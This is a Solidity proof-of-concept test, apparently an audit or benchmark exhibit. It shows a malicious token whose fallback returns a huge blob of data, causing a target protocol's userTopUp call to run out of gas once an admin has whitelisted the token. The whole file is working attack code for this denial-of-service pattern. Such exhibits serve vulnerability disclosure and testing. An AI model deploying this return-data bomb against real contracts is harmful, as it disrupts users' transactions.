// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReturnBombToken_9110_L03_r2 {
    fallback() external {
        assembly {
            return(0, 1000000)
        }
    }
}

contract Exploit_9110_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);

        address attacker = address(0xBEEF);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Admin enables the malicious token as a payment address.
        ReturnBombToken_9110_L03_r2 bomb = new ReturnBombToken_9110_L03_r2();
        blueprint.addPaymentAddress(address(bomb));

        // Victim calls userTopUp with the malicious token and a dust amount.
        // The return-data bomb causes the call to run out of gas.
        vm.prank(victim);
        (bool success,) = address(blueprint).call{gas: 500_000}(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(bomb), 1)
        );
        assertFalse(success, "userTopUp should revert due to return-data bomb");

        // amount == 0 is rejected before the external call.
        vm.prank(victim);
        (bool zeroSuccess,) = address(blueprint).call{gas: 500_000}(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(bomb), 0)
        );
        assertFalse(zeroSuccess, "zero amount should revert");
    }
}
